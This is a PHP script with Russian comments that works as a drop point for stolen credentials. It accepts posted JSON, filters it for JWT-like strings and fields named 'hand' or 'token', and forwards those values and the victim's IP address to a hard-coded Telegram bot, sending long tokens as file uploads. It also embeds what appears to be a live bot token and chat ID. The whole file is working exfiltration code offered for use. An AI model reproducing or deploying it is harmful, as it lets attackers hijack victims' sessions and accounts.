<?php
$BOT_TOKEN = '8862187284:AAHS8R2lxGRSDs9oMYcaka7W1GlSYW_NobI';
$CHAT_ID = '6215732870';

$data = json_decode(file_get_contents('php://input'), true);

if ($data) {
    $message = "🎯 *НОВЫЙ HAND!*\n\n";
    $message .= "📅 " . date('H:i:s d.m.Y') . "\n";
    $message .= "🌐 IP: " . ($_SERVER['HTTP_CF_CONNECTING_IP'] ?? $_SERVER['REMOTE_ADDR'] ?? 'unknown') . "\n";
    
    $found = false;
    
    // Проверяем все найденные данные
    foreach ($data as $key => $value) {
        if (is_string($value) && strlen($value) > 40) {
            // Ищем handshake-like строки
            if (strpos($value, 'eyJ') !== false || strpos($key, 'hand') !== false || strpos($key, 'token') !== false) {
                $message .= "\n🔑 *{$key}*:\n";
                $message .= "`" . substr($value, 0, 300) . "`\n";
                $found = true;
            }
        }
    }
    
    // Если нашли что-то ценное - отправляем
    if ($found) {
        sendToTelegram($message);
        
        // Если длинный токен - отправляем отдельным файлом
        foreach ($data as $key => $value) {
            if (is_string($value) && strlen($value) > 200) {
                sendFileToTelegram($value, $key);
            }
        }
    } else {
        // Сохраняем для анализа
        file_put_contents('debug_' . date('Ymd_His') . '.txt', json_encode($data));
    }
}

function sendToTelegram($text) {
    global $BOT_TOKEN, $CHAT_ID;
    $url = "https://api.telegram.org/bot{$BOT_TOKEN}/sendMessage";
    $post = ['chat_id' => $CHAT_ID, 'text' => $text, 'parse_mode' => 'Markdown'];
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($post));
    curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 5);
    curl_exec($ch);
    curl_close($ch);
}

function sendFileToTelegram($content, $filename) {
    global $BOT_TOKEN, $CHAT_ID;
    $url = "https://api.telegram.org/bot{$BOT_TOKEN}/sendDocument";
    $boundary = uniqid();
    $body = "--$boundary\r\n";
    $body .= "Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n$CHAT_ID\r\n";
    $body .= "--$boundary\r\n";
    $body .= "Content-Disposition: form-data; name=\"document\"; filename=\"{$filename}.txt\"\r\n";
    $body .= "Content-Type: text/plain\r\n\r\n";
    $body .= $content . "\r\n";
    $body .= "--$boundary--";
    
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $body);
    curl_setopt($ch, CURLOPT_HTTPHEADER, ["Content-Type: multipart/form-data; boundary=$boundary"]);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 5);
    curl_exec($ch);
    curl_close($ch);
}
?>